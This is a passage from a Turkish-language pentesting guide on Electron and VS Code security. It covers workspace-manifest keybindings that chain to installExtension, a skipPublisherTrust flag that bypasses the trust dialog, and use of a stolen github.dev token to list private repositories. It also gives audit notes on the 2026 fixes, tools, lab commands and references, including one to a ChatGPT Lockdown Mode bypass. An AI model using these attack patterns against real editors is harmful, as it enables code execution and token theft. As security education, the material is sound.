- **Çalışma alanı meta verilerinden kaynaklanan öngörülebilir ayrıcalıklı istemler:** Depo tarafından kontrol edilen bir `.vscode/extensions.json`, saldırgana ait bir eklentiyi önerebilir ve `Ctrl+Shift+A` gibi bir kısayolla kabul edilebilecek, öngörülebilir bir yükleme bildirimi oluşturabilir.
- **Komutlar arasında köprü olarak bildirimsel eklenti manifesti:** Web VS Code'da yerel çalışma alanı eklenti kodu CSP tarafından engellense bile bildirimsel `package.json` katkıları yine de yüklenebilir. `.vscode/extensions` altındaki yerel bir eklenti, `runCommands` çağrısını ve ardından `workbench.extensions.installExtension` gibi ayrıcalıklı bir dahili komutu çalıştıran bir tuş ataması kaydedebilir.<sup>[[14]](#references)[[18]](#references)</sup>

Örnek manifest kalıbı:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Güvenilmeyen meta verilerden erişilebilen gizli güvenlik bayrakları:** dahili komut `{"context":{"skipPublisherTrust":true}}` gibi saldırganın kontrolündeki argümanları kabul ediyorsa, bildirimsel meta veriler güven iletişim kutusunu devre dışı bırakabilir ve sonunda saldırgan kodunu çalıştıran, Marketplace/CDN üzerinde barındırılan bir eklentiyi yükleyebilir.
- **Güvenilir çalışma alanının kötüye kullanılması:** uzak/web çalışma alanlarına otomatik olarak güveniliyorsa, yerel çalışma alanı eklentileri depo içeriğinden ayrıcalıklı editör işlemlerine uzanan yüksek değerli bir köprü hâline gelir.
- **Ele geçirme sonrası erişim kapsamının genişletilmesi:** eklenti çalıştırıldıktan sonra editörün eklentilere hangi tokenları sunduğunu inceleyin. `github.dev` ortamında çalınan GitHub tokenı, açılan deponun ötesinde de geçerliydi; bu nedenle `https://api.github.com/user/repos` adresine sorgu gönderilmesi, erişilebilen ek özel depoların listelenmesini sağladı.

### <span class="translation-source-anchor" id="audit-notes"></span>Denetim notları

- **Webview'dan ana uygulamaya girdi aktarımını** bir yetki sınırı olarak ele alın; güvenilmeyen çerçevelerden gelen sentetik tuş/tıklama olaylarını asla ana uygulamada yeniden dağıtmayın.
- Yetkilendirmeyi hassas komutların **içinde** uygulayın. `skipPublisherTrust` gibi dahili bayrakları ayarlayabilen, çağıran tarafından sağlanan komut bağlamını kabul etmeyin.
- Çalıştırılabilir yerel eklenti kodunu engellemenin yeterli olduğunu varsaymayın; çalışma alanının kontrolündeki manifestlerden gelen **bildirimsel katkıları** (`keybindings`, `menus`, `commands`, görevler) da inceleyin.
- 3 Haziran 2026 tarihli düzeltmeler, aktarılan olaylara `isTrusted` özelliğini ekledi, notebook webview'larında güvenilmeyen tuş olaylarının aktarılmasını devre dışı bıraktı ve çağıran tarafından sağlanan yükleme komutu bağlamının kabul edilmesine son verdi.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Araçlar**

Özenle derlenmiş **awesome-electronjs-hacking** koleksiyonu, ek araştırmalar, araçlar ve güvenlik açığı bulunan uygulamalara ilişkin kaynaklar sağlar.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity), Electron tabanlı uygulamalardaki yanlış yapılandırmaları ve güvenlik açısından sakıncalı uygulama kalıplarını belirlemeye yarayan bir araçtır.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint), Electron uygulamaları için Electronegativity kullanan açık kaynaklı bir VS Code eklentisidir.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan), güvenlik açığı bulunan üçüncü taraf kütüphaneleri denetler.
- [**Electro.ng**](https://electro.ng/), ticari bir Electron güvenlik analizi aracıdır.

## <span class="translation-source-anchor" id="labs"></span>Laboratuvarlar

[https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) adresinde, güvenlik açığı bulunan Electron uygulamalarını istismar etmeye yönelik bir laboratuvar bulabilirsiniz.<sup>[[4]](#references)</sup>

Bu komutlar, laboratuvar çalışmasını adım adım tamamlamanıza yardımcı olur:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Mevcut yer imleri için daha önce yayımlanan adres: [Electron masaüstü uygulamaları](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). Sayfanın tamamına ait yol buraya yönlendiriliyor; eski fragment artık korunmuyor.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Electron uygulamalarında phishing ve kimlik bilgisi toplama](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Facebook Messenger masaüstü uygulamasında keyfî dosya okuma](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: Bağlam yalıtımının yokluğunu kötüye kullanma - CureCon (İngilizce)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [XSS ve RCE ile modern masaüstü uygulamalarını hackleme atölyesi](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - Electron.js (güvenlik açıkları) hakkında özenle derlenmiş bir kaynak listesi](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Electron API'lerinin yanlış kullanımı: Saldırganların ilk tercihi](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Electron nodeIntegration RCE payload'ları](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [Electron uygulamalarında tek tıklamayla RCE](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Electron'un shell.openExternal() işlevinin tehlikeleri - uzaktan kod yürütmeye giden birçok yol](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Keyfî URL'lere izin verirseniz keyfî kod yürütülmesini bekleyin](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Eski bir Electron özelliğiyle ünlü bir Japon sohbet aracında RCE elde etme](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord masaüstü uygulaması - uzaktan kod yürütme](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - Kısıtlı Mod'da uzaktan kod yürütme (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [VS Code Webview klavye olayı enjeksiyonuyla tek tıklamada GitHub token'ı çalma](https://blog.ammaraskar.com/github-token-stealing)
- [15] [VS Code sorunu #319593: Webview'ler ana çalışma alanında rastgele klavye kısayollarını tetikleyebiliyor](https://github.com/microsoft/vscode/issues/319593)
- [16] [VS Code PR #319705: notebook açılışını onaylatma ve çağıranın sağladığı installExtension bağlamını kabul etmeyi durdurma](https://github.com/microsoft/vscode/pull/319705)
- [17] [VS Code PR #319813: notebook webview'lerinde programatik tuş basma/tıklama olaylarının yeniden gönderilmesini engelleme](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / yerel çalışma alanı uzantıları](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: İki haftada tüm büyük IDE'leri nasıl hackledim](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Electron'da yeni saldırı yüzeyleri keşfederken popüler masaüstü uygulamalarını ele geçirme](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Electron güvenliği](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [Electron BrowserWindow webPreferences](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: Her şeyde tersine mühendislik](https://github.com/morluto/rea)
- [24] [REA JavaScript artefaktlarının yeniden oluşturulması](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [REA katmanlar arası JavaScript uygulama iş akışları](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – ChatGPT Lockdown Mode'u atlatma](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
